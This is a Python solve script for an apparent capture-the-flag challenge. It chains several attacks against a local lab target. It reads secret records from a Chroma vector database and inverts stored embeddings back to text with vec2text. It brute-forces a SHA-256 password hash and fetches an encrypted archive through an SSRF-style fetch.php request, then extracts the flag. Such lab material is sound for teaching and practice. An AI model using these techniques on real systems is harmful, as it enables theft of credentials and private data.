import requests
import py7zr, io
import hashlib
import itertools
import string
import tempfile
from pathlib import Path

SPECIAL_CHARS = string.punctuation  # !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~

def crack_sha256(target_hash: str, prepend: str, append: str, length: int = 3):
    target_hash = target_hash.lower()

    for combo in itertools.product(SPECIAL_CHARS, repeat=length):
        word = prepend + "".join(combo) + append
        if hashlib.sha256(word.encode()).hexdigest() == target_hash:
            return word

    return None

def extract7zFlag(password: str, base_url: str = 'http://localhost') -> str:
    response = requests.get(
        f'{base_url.rstrip("/")}/fetch.php',
        params={'url': 'http://localhost/files/specs.7z'},
        timeout=10,
    )
    response.raise_for_status()
    if len(response.content) > 1024 * 1024:
        raise RuntimeError('archive response exceeded 1 MiB')

    with tempfile.TemporaryDirectory(prefix='vecnet-solve-') as extraction_dir:
        with py7zr.SevenZipFile(io.BytesIO(response.content), mode='r', password=password) as archive:
            archive.extract(path=extraction_dir, targets=['flag.txt'])
        flag_path = Path(extraction_dir) / 'flag.txt'
        if not flag_path.is_file():
            raise RuntimeError('archive did not contain flag.txt')
        return flag_path.read_text(encoding='utf-8')

def invertEmbeddings(embeddings):
    import vec2text

    print("Loading corrector model. Please wait...")
    inversion_model = vec2text.models.InversionModel.from_pretrained("jxm/gtr__nq__32")
    corrector_model = vec2text.models.CorrectorEncoderModel.from_pretrained("jxm/gtr__nq__32__correct")    
    corrector = vec2text.load_corrector(inversion_model, corrector_model)
    model_device = next(inversion_model.parameters()).device
    embeddings = embeddings.to(model_device)

    print("Inversion starting. Please wait...")
    inverted = vec2text.invert_embeddings(embeddings=embeddings,
                                          corrector=corrector,
                                          num_steps=4,
                                          sequence_beam_width=5)
    return inverted[0]

def extractEmbeddings(client):
    import torch

    collection = client.get_collection('VecNetDB')
    embeddings = collection.get(ids="user_password_requirements", include=["embeddings"])["embeddings"]

    # convert embeddings to torch tensor for vec2text inversion
    embeddings = torch.tensor(embeddings, dtype=torch.float32)

    return embeddings

def extractHash(client) -> str:
    collection = client.get_collection('VecNetDB')
    return collection.get(ids="user_hash_sha256")["documents"][0]

def extractMagicString(client) -> str:
    collection = client.get_collection('VecNetDB')
    return collection.get(ids="magic_string")["documents"][0]

def main():
    import chromadb

    print("Connecting to client...")
    client = chromadb.HttpClient(host='localhost', port=8000)

    target_hash = extractHash(client)
    magic_string = extractMagicString(client)
    embeddings = extractEmbeddings(client)
    inverted = invertEmbeddings(embeddings)
    print(f"Inverted string: {inverted}")

    # Mail supplies the initials; the inverted sentence supplies the password shape.
    password = crack_sha256(target_hash, prepend="GR", length=3, append=magic_string)
    if password is None:
        raise RuntimeError('no password matched the stored hash')

    flag = extract7zFlag(password)
    print(f"Flag: {flag}")


if __name__ == '__main__':
    main()
